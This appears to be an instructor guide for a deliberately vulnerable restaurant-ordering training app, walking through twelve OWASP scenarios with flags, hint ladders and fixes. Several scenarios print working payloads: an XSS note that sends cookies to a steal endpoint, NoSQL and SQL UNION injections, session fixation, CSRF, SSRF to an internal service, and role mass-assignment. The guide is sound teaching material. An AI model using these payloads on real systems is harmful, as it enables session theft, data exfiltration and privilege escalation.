# TableTap Facilitator Guide (Instructors Only — Do Not Share With Teams)

## Workshop Flow (Day 2)
1. **Setup**: `docker compose up --build`, verify `http://127.0.0.1:5173`, `http://127.0.0.1:4000`, and `npm run test:all` (all 12 should report `FAIL (Vulnerable)`).
2. **New Topics**: CSRF, SSRF, Zod validation vs parameterized queries.
3. **Revision With Live Examples**: Session hijacking/fixation, Stored XSS cookie theft, IDOR & Dining Sessions, SQLi & NoSQLi, Brute force, Dynamic RBAC.
4. **Guided + Team Hardening**: Teams toggle or inspect each `SECURE_*` implementation, verify with `npm run test:all`.
5. **Debrief**: Discuss defense-in-depth, fail-closed design, and why Zod alone does not stop SQLi/SSRF.

---

## Scenario 1: IDOR / BOLA & Dining Sessions (A01)
- **Flags**: `FLAG{idor_table_2_history}`, `FLAG{idor_uuid_prev_guest}`
- **Interactive Teaching Progression**:
  1. **Question 1 (Sequential IDs)**: Guest scans Table 1 (`/table/1`) and calls `GET /api/tables/1/orders`. What happens if they change `1` to `2`? They see Table 2's past order and `FLAG{idor_table_2_history}`.
  2. **Question 2 (UUIDs — Mode 2)**: Suppose we switch table URLs to UUIDs (`22222222-2222-4222-8222-222222222202` / Table 3 `33333333-3333-4333-8333-333333333303`). Is IDOR solved? **No!** Anyone who scans Table 3's physical QR code next still sees the previous guest's history (`FLAG{idor_uuid_prev_guest}`) because a *table* is permanent while a *guest visit* is temporary.
  3. **Question 3 (The Real Fix — Dining Sessions)**: Separate `Table` from `DiningSession`:
     - Guest scans QR (`POST /api/sessions/scan`) -> `PENDING_APPROVAL`.
     - Staff approves (`POST /api/sessions/:id/approve`) -> `OPEN`.
     - Orders belong to `sessionId`, guest holds `guestToken`.
     - Server checks `status === 'OPEN'`, `expiresAt`, and `idleTimeoutMinutes` on every request.
     - Cashier marks bill paid (`BILL_SETTLED`) or staff force-closes (`CLOSED`) -> guest access ends immediately.
- **Hint Ladder**:
  - Hint 1: Check `GET /api/tables/2/orders` without logging in.
  - Hint 2: Try querying Table 3 by its UUID—why does old history still appear?
  - Hint 3: Look at `api/src/routes/tablesAndSessions.js` and `DiningSession.js`.
- **Discussion**: Why is `BILL_SETTLED` revocation needed even when the session cookie hasn't expired?

---

## Scenario 2: Session Hijacking & Fixation (A07)
- **Exploit**:
  1. Visit `/api/login?sid=attacker-fixed-123` — server reuses `attacker-fixed-123`.
  2. Read `document.cookie` in DevTools (no `HttpOnly`).
  3. Call `POST /api/logout`, then replay `Cookie: sid=...` against `/api/me` — still authenticated!
- **Hint Ladder**:
  - Hint 1: Inspect `Set-Cookie` headers on login.
  - Hint 2: Can you pass `?sid=custom` in the URL before logging in?
  - Hint 3: Check `getCookieOptions()` and `/logout` in `api/src/middleware/auth.js` and `api/src/routes/auth.js`.
- **Fix (`SECURE_SESSION=true`)**: `HttpOnly`, `SameSite`, `maxAge`, rotate `sid` on login, revoke in MongoDB on logout.

---

## Scenario 3: Stored XSS (A05)
- **Exploit**:
  1. Place an order with note: `<img src=x onerror="fetch('http://127.0.0.1:4000/steal?c='+encodeURIComponent(document.cookie))">`.
  2. Open `/kitchen` as staff (`abebe_chef`).
  3. Check `http://127.0.0.1:4000/stolen` — staff `sid` cookie is exfiltrated!
- **Hint Ladder**:
  - Hint 1: Where does the guest's "Note to Kitchen" get rendered?
  - Hint 2: Look at `web/src/pages/KitchenPage.jsx`.
  - Hint 3: Combine React text rendering with a `Content-Security-Policy` header (`SECURE_XSS=true`).

---

## Scenario 4: NoSQL Injection (A05)
- **Flag**: `FLAG{nosql_injection_auth_bypass}`
- **Exploit**:
  - Login bypass: `POST /api/login` with `{"username":"admin","password":{"$ne":null}}`.
  - Menu search: `GET /api/menu?name[$ne]=Doro%20Wat`.
- **Hint Ladder**:
  - Hint 1: Express 4 uses the `extended` query parser by default.
  - Hint 2: What happens if `req.body.password` is an object instead of a string?
  - Hint 3: Validate types with Zod and compare `bcrypt` hashes (`SECURE_NOSQL=true`).

---

## Scenario 5: SQL Injection (A05)
- **Flag**: `FLAG{sqli_union_sqlite_secrets}`
- **Exploit**:
  - As cashier/admin, call `GET /api/report?item=' UNION SELECT 1,secret_key,secret_value,0,0,'x' FROM internal_secrets--`.
- **Hint Ladder**:
  - Hint 1: The sales report uses SQLite (`api/src/routes/reports.js`).
  - Hint 2: Look at how `item` and `sort` are interpolated into the SQL string.
  - Hint 3: Use `?` placeholders for values AND an allow-list for `ORDER BY` (`SECURE_SQL=true`).

---

## Scenario 6: Brute Force & Weak Auth (A07)
- **Exploit**:
  - Try `admin` / `wrong` vs `nobody` / `wrong` — different error messages (`Incorrect password` vs `User not found`).
  - Default weak password `admin` / `admin123` with no rate limit.
- **Hint Ladder**:
  - Hint 1: Compare the error messages for valid vs invalid usernames.
  - Hint 2: Send 10 rapid login requests—nothing slows you down.
  - Hint 3: Enable `express-rate-limit`, generic errors, strong password policy, and TOTP MFA (`SECURE_AUTH=true`).

---

## Scenario 7: Hardcoded & Client-Trusted Roles -> Dynamic RBAC (A01, A08)
- **Flag**: `FLAG{mass_assignment_admin_role}`
- **Exploit**:
  - Send `X-Role: admin` header to `GET /api/roles` without logging in.
  - `POST /api/register` with `{"username":"eve","password":"Password123!","role":"admin"}`.
- **Interactive Teaching**:
  - Ask: *What goes wrong when roles are hardcoded in `if (user.role === 'admin')` or trusted from `localStorage`?*
  - Show Dynamic RBAC (`SECURE_ROLES=true`): Roles stored in MongoDB with granular permissions (`orders:refund`, `roles:manage`), loaded fresh on every request (immediate demotion), branch-scoped (`branchId`), and Roles CRUD protected against privilege escalation (cannot grant permissions you don't hold, cannot edit own role, cannot delete/demote last admin).

---

## Scenario 8: CSRF (A01)
- **Flag**: `FLAG{csrf_cashier_refund_forged}`
- **Exploit**:
  1. Log in as `tigist_cashier` in TableTap (`127.0.0.1:5173`).
  2. Open `http://127.0.0.1:4000` (Evil Site), paste an Order ID, click "Claim Free Coupon".
  3. The browser sends the `sid` cookie automatically and refunds the order!
- **Fix (`SECURE_CSRF=true`)**: `SameSite=Strict`, `Origin`/`Referer` check, and session-bound `X-CSRF-Token`.

---

## Scenario 9: SSRF (A01)
- **Flag**: `FLAG{ssrf_internal_service_secrets}`
- **Exploit**:
  - In Admin Panel -> "Import Menu Image by URL", submit `http://internal-service:5000/secrets`.
  - The API fetches the Docker-internal service and returns its secrets and flag.
- **Fix (`SECURE_SSRF=true`)**: Enforce `https:`, hostname allow-list, DNS resolution + private/link-local IP blocking, `redirect: 'error'`.

---

## Scenario 10: Client-Trusted Input (A06, A08)
- **Flag**: `FLAG{client_trusted_price_tampering}`
- **Exploit**:
  - `POST /api/orders` with `quantity: -5`, `price: 0.01`, `total: -10`.
- **Fix (`SECURE_VALIDATION=true`)**: Validate shape/types with Zod and compute prices/totals server-side from MongoDB.
- **Discussion**: Zod rejects wrong types (helping stop NoSQL object injection), *but* it does not replace parameterized SQL queries or SSRF IP checks.

---

## Scenario 11: Misconfiguration & Errors (A02, A10)
- **Exploit**:
  - Send `Origin: http://evil.example` -> API reflects it with `Access-Control-Allow-Credentials: true`.
  - Hit `GET /api/debug/error` -> raw stack trace and internal MongoDB URI leaked.
- **Fix (`SECURE_ERRORS=true`)**: Exact-origin CORS, `helmet()`, central error handler returning `{ error, ref }`, fail-closed permission checks.

---

## Scenario 12: Security Logging (A09)
- **Exploit**:
  - In vulnerable mode, failed logins log raw passwords (`AUTH_ATTEMPT_RAW`) or nothing useful for access denials/role changes.
- **Fix (`SECURE_LOGGING=true`)**: Structured JSON events (`AUTH_FAILURE`, `ACCESS_DENIED`, `ROLE_CHANGED`, `SESSION_CLOSED`) with sensitive keys redacted, visible live in `/logs`.
